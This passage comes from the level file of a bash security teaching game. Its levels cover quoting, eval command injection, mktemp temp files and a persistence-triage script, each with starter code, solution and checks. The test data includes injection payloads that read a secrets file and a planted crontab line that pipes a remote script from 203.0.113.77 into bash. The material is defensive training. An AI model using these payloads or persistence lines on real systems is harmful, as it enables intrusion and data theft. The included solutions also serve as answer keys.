- Quote every use: `cp -- "$f" "backup/$name"`. `--` tells `cp` that nothing after it is an option, which matters for a file called `-v`.
- `${f#reports/}` strips the folder prefix to get the bare name.
- `[ -e "$f" ] || continue` skips the literal `reports/*` you get when the folder is empty.

## debrief

Unquoted expansion turns file names into code: spaces split them, `*` and `[` expand them, and a leading `-` turns them into options. The same bug in a cleanup script (`rm $f`) has deleted far more than intended. ShellCheck (SC2086, SC2045) flags every case in this level.

## check

- case main: Spaces in names
- case nasty: Brackets, stars and dashes
- forbid /\$\(ls/: Loop over a glob instead of parsing ls.

@@@ level sh-17
title: Eval is evil
act: 7
concepts: eval, input validation, printf
read: bash-quoting, vuln-command-injection

## brief

`greet.sh NAME` is run by a web hook with a name taken from a form. It uses `eval`, so the name is executed as code: `x; cat secrets.txt` prints the secrets file. Try it with **Run**.

Rewrite the script:

- accept only names of 1 to 32 letters, digits, `_` or `-`; anything else prints `invalid name` and exits with status 1
- print `Hello, NAME` with `printf`, never `eval`

## files

```file secrets.txt
DB_PASSWORD=Sup3rS3cretDBpass
```

```args case=main
x; cat secrets.txt
```

```args case=normal
ana_ruiz
```

```args case=subshell
$(cat secrets.txt)
```

```args case=empty
```

## starter

```bash starter
#!/bin/bash
# greet.sh NAME
eval "echo Hello, $1"
```

## solution

```bash solution
#!/bin/bash
name=$1
if [[ ! $name =~ ^[A-Za-z0-9_-]{1,32}$ ]]; then
  echo "invalid name"
  exit 1
fi
printf 'Hello, %s\n' "$name"
```

## hints

- `[[ $name =~ ^[A-Za-z0-9_-]{1,32}$ ]]` is true only when the whole name matches.
- `printf 'Hello, %s\n' "$name"` prints the value as data; nothing in it is run.
- An empty name fails the `{1,32}` length rule.

## debrief

`eval` with any outside input is command injection (CWE-78) waiting to happen; so are `bash -c "$input"`, backticks and unquoted `$( )`. Validate against an allow-list, and pass values as arguments or `printf` data rather than splicing them into code.

## check

- case main: An injection attempt
- case normal: A normal name
- case subshell: Command substitution
- case empty: No name
- forbid /\beval\b/: Remove eval entirely.

@@@ level sh-18
title: Safe temp files
act: 7
concepts: mktemp, trap, cleanup
read: bash-tempfiles, vuln-tempfiles

## brief

This report job writes its working data to `/tmp/report.txt`. A fixed name in a shared folder is a gift to a local attacker: they can create that file (or a symlink with that name) first and read, or redirect, what you write.

Keep the output identical, but:

- create the working file with `mktemp`
- remove it on exit with `trap 'rm -f "$tmp"' EXIT`

The report lists failed logins per user, busiest first:

```text
root 3
oracle 1
```

## files

```file auth.log
Mar 14 02:13:05 web01 sshd[2201]: Failed password for root from 203.0.113.9 port 52144 ssh2
Mar 14 02:13:09 web01 sshd[2203]: Failed password for invalid user oracle from 203.0.113.9 port 52150 ssh2
Mar 14 02:13:12 web01 sshd[2205]: Failed password for root from 203.0.113.9 port 52162 ssh2
Mar 14 02:14:02 web01 sshd[2210]: Failed password for root from 198.51.100.23 port 40022 ssh2
Mar 14 02:16:44 web01 sshd[2240]: Accepted password for deploy from 192.0.2.44 port 1022 ssh2
```

```file auth.log case=other
Mar 15 01:00:00 web01 sshd[1]: Failed password for invalid user admin from 192.0.2.9 port 1 ssh2
Mar 15 01:00:01 web01 sshd[2]: Failed password for invalid user admin from 192.0.2.9 port 2 ssh2
Mar 15 01:00:02 web01 sshd[3]: Failed password for deploy from 192.0.2.9 port 3 ssh2
```

## starter

```bash starter
#!/bin/bash
grep "Failed password" auth.log | sed -E 's/.*Failed password for (invalid user )?([^ ]+) .*/\2/' > /tmp/report.txt
sort /tmp/report.txt | uniq -c | sort -k1,1nr -k2,2 | awk '{print $2, $1}'
rm /tmp/report.txt
```

## solution

```bash solution
#!/bin/bash
tmp=$(mktemp)
trap 'rm -f "$tmp"' EXIT
grep "Failed password" auth.log | sed -E 's/.*Failed password for (invalid user )?([^ ]+) .*/\2/' > "$tmp"
sort "$tmp" | uniq -c | sort -k1,1nr -k2,2 | awk '{print $2, $1}'
```

## hints

- `tmp=$(mktemp)` creates a new, uniquely named file only you can read, and stores its path.
- `trap 'rm -f "$tmp"' EXIT` runs the clean-up however the script ends, even after an error.
- Use `"$tmp"` everywhere the old script used `/tmp/report.txt`.

## debrief

Predictable temp names (CWE-377) have given local attackers root more than once, through symlink tricks against scripts run by root. `mktemp` creates the file atomically with a random name and private permissions; `trap ... EXIT` makes sure it is gone afterwards.

## check

- case main: The sample log
- case other: Another night
- require /mktemp/: Create the working file with mktemp.
- require /trap\s/: Clean up with trap ... EXIT.
- forbid /\/tmp\/report/: Do not use the fixed name /tmp/report.txt.

@@@ level sh-20
title: Persistence hunt
act: 7
difficulty: boss
concepts: everything so far
read: linux-persistence, bash-find, bash-awk

## brief

The compromised server's disk is mounted at `image/`, and `exe.txt` holds `ls -l /proc/*/exe` from the live box. Write a triage script that reports five kinds of persistence, each under a heading, in this order:

1. `[accounts]`: users other than root with UID 0, as `NAME has UID 0`
2. `[ssh keys]`: lines in `image/home/*/.ssh/authorized_keys` and `image/root/.ssh/authorized_keys` whose key comment (the last word) does not end in `@kestrel.example`, as `FILE: COMMENT`
3. `[cron]`: lines in `image/etc/crontab` that pipe `curl` or `wget` into `sh` or `bash`, printed as they are
4. `[services]`: files in `image/etc/systemd/system/*.service` whose `ExecStart=` path starts with `/tmp/`, `/var/tmp/` or `/dev/shm/`, as `NAME.service runs PATH`
5. `[processes]`: lines of `exe.txt` ending in `(deleted)`, as `PID runs a deleted binary: PATH`

End with `N findings`. Headings always print, even when empty. Files are checked in glob (sorted) order.

## files

```file image/etc/passwd
root:x:0:0:root:/root:/bin/bash
deploy:x:1001:1001::/home/deploy:/bin/bash
sysupdate:x:0:0::/root:/bin/bash
ana:x:1002:1002::/home/ana:/bin/zsh
```

```file image/root/.ssh/authorized_keys
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl admin@kestrel.example
```

```file image/home/deploy/.ssh/authorized_keys
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGq2fYqUeAA6M4i5Bq8m9Zq4D8XyGQ3zjRk6c1o0bC7a deploy@kestrel.example
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7k9lR2n2xvW8bT3p0bKq root@kali
```

```file image/home/ana/.ssh/authorized_keys
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIB7V2xTq0lHk3cJm5g9n1wPz4rS8uYvA6dE0fG2hI3jK ana@kestrel.example
```

```file image/etc/crontab
17 * * * * root cd / && run-parts --report /etc/cron.hourly
*/5 * * * * root curl -fsSL http://203.0.113.77/u.sh | bash
```

```file image/etc/systemd/system/nginx.service
[Unit]
Description=nginx
[Service]
ExecStart=/usr/sbin/nginx -g 'daemon off;'
```

```file image/etc/systemd/system/dbus-helper.service
[Unit]
Description=D-Bus helper
[Service]
ExecStart=/dev/shm/.dbus-helper --quiet
Restart=always
```

```file exe.txt
lrwxrwxrwx 1 root root 0 Mar 14 02:50 /proc/1/exe -> /usr/lib/systemd/systemd
lrwxrwxrwx 1 www-data www-data 0 Mar 14 02:50 /proc/901/exe -> /usr/sbin/nginx
lrwxrwxrwx 1 root root 0 Mar 14 02:50 /proc/3310/exe -> /tmp/.x (deleted)
```

```file image/etc/passwd case=clean
root:x:0:0:root:/root:/bin/bash
ana:x:1002:1002::/home/ana:/bin/zsh
```

```file image/home/deploy/.ssh/authorized_keys case=clean
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGq2fYqUeAA6M4i5Bq8m9Zq4D8XyGQ3zjRk6c1o0bC7a deploy@kestrel.example
```

```file image/etc/crontab case=clean
17 * * * * root cd / && run-parts --report /etc/cron.hourly
```

```file exe.txt case=clean
lrwxrwxrwx 1 root root 0 Mar 15 08:00 /proc/1/exe -> /usr/lib/systemd/systemd
```

```remove image/etc/systemd/system/dbus-helper.service case=clean
```

## starter

```bash starter
#!/bin/bash
findings=0

echo "[accounts]"
# ...

echo "$findings findings"
```

## solution

```bash solution
#!/bin/bash
findings=0

echo "[accounts]"
while IFS=: read -r name _ uid _; do
  if [ "$uid" -eq 0 ] && [ "$name" != "root" ]; then
    echo "$name has UID 0"
    findings=$((findings + 1))
  fi
done < image/etc/passwd

echo "[ssh keys]"
for file in image/home/*/.ssh/authorized_keys image/root/.ssh/authorized_keys; do
  [ -f "$file" ] || continue
  while read -r line; do
    [ -z "$line" ] && continue
    comment=${line##* }
    if [[ $comment != *@kestrel.example ]]; then
      echo "$file: $comment"
      findings=$((findings + 1))
    fi
  done < "$file"
done

echo "[cron]"
while IFS= read -r line; do
  if [[ $line =~ (curl|wget).*\|[[:space:]]*(ba)?sh ]]; then
    echo "$line"
    findings=$((findings + 1))
  fi
done < image/etc/crontab

echo "[services]"
for unit in image/etc/systemd/system/*.service; do
  [ -f "$unit" ] || continue
  path=$(grep -E '^ExecStart=' "$unit" | head -1 | sed -E 's/^ExecStart=([^ ]+).*/\1/')
  case "$path" in
    /tmp/*|/var/tmp/*|/dev/shm/*)
      echo "${unit##*/} runs $path"
      findings=$((findings + 1))
      ;;
  esac
done

echo "[processes]"
while read -r line; do
  if [[ $line == *"(deleted)" ]]; then
    pid=$(echo "$line" | sed -E 's|.*/proc/([0-9]+)/exe.*|\1|')
    target=$(echo "$line" | sed -E 's/.* -> (.*) \(deleted\)$/\1/')
    echo "$pid runs a deleted binary: $target"
    findings=$((findings + 1))
  fi
done < exe.txt

echo "$findings findings"
```

## hints

- Build it one section at a time and press **Run** after each.
- `${line##* }` keeps everything after the last space: the key comment.
- `[[ $comment != *@kestrel.example ]]` is a pattern test, true when the comment does not end with the company domain.
- `${unit##*/}` strips the folder from a path; `sed -E 's/^ExecStart=([^ ]+).*/\1/'` keeps the program path.
- Increase `findings` in every section and print it last.

## debrief

Each of these is a real, common Linux persistence technique (MITRE ATT&CK T1136 accounts, T1098.004 SSH keys, T1053.003 cron, T1543.002 systemd services), and a binary that deleted itself after starting is a strong sign of malware. Tools such as osquery, Velociraptor and chkrootkit automate these checks; knowing how to do them by hand is what lets you trust (and extend) their results.

## check

- case main: The compromised server
- case clean: A clean server
